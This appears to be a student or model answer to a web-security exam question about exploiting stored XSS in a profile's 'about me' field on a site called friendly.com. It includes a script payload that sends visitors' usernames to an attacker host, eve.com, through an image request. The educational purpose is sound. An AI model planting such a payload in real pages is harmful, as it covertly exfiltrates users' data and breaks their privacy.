```markdown
# Answer to Question A: Privacy Violation

Eve can exploit the Cross-Site Scripting (XSS) vulnerability in the *about me* section to discover the usernames of users visiting her profile. Here's a step-by-step explanation:

1. **Inject Malicious Script**: Eve can include a malicious JavaScript code in her *about me* section. For example:
   ```html
   <script>
     var img = new Image();
     img.src = "http://eve.com/steal?username=" + document.querySelector('.username').innerText;
   </script>
   ```
   This script creates a new image object and sets its source to a URL that includes the username displayed on the page.

2. **Exfiltrate Data**: When a user visits Eve's profile, the script will execute in the context of the user's browser. The script will extract the username from the page (assuming it's in an element with the class `username`) and send it to Eve's server (`eve.com`) via a GET request disguised as an image request.

3. **Log Received Usernames**: Eve can set up a server to log all incoming requests to `http://eve.com/steal`. Each request will contain the username of a user who visited her profile.

4. **Privacy Violation**: This method allows Eve to violate the privacy of friendly.com users by discovering their usernames, which contradicts the website's property that a user cannot know who visited his profile.

This approach leverages the XSS vulnerability to exfiltrate sensitive information (usernames) to Eve's server, thereby compromising the privacy of friendly.com users.
```
